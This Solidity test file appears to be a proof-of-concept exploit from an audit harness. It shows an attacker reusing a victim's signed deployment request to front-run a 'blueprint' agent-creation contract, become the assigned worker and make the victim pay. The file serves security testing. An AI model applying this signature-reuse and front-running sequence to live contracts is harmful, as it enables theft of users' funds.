// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_213_L14_r1 is ExhibitHarness {
    uint256 private constant VICTIM_PK = 0xB0B;
    uint256 private constant COST = 100e18;
    string private constant BASE64 = "eyJ0eXBlIjoiREEifQ==";
    string private constant SERVER = "app.crestal.network";

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
    }

    function _fundVictim(address victim) private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _signVictim(uint256 pk, bytes32 projectId) private view returns (bytes memory sig) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, BASE64, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        sig = abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        address victim = vm.addr(VICTIM_PK);
        address attacker = address(0xA77AC);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        _setupPayment();
        _fundVictim(victim);

        bytes32 projectA = keccak256("projectA");
        vm.prank(victim);
        bytes32 requestA = blueprint.createAgentWithToken(
            projectA, BASE64, address(0), SERVER, address(mockToken)
        );

        address worker1 = address(0x1111);
        vm.prank(worker1);
        bool okBefore = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projectA, requestA)
        );
        assertTrue(okBefore, "legit worker could not pick request before attack");

        bytes32 projectB = keccak256("projectB");
        bytes memory sig = _signVictim(VICTIM_PK, projectB);

        vm.prank(attacker);
        bytes32 requestB = blueprint.createAgentWithTokenWithSig(
            projectB, BASE64, address(0), SERVER, address(mockToken), sig
        );

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(projectB, requestB);

        (, address assigned) = blueprint.requestDeploymentStatus(requestB);
        assertEq(assigned, attacker, "attacker did not become worker");
        assertEq(mockToken.balanceOf(victim), 800e18, "victim did not pay for relayed request");

        address worker2 = address(0x2222);
        vm.prank(worker2);
        bool okAfter = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projectB, requestB)
        );
        assertFalse(okAfter, "fresh worker could still pick request after attack");
    }
}
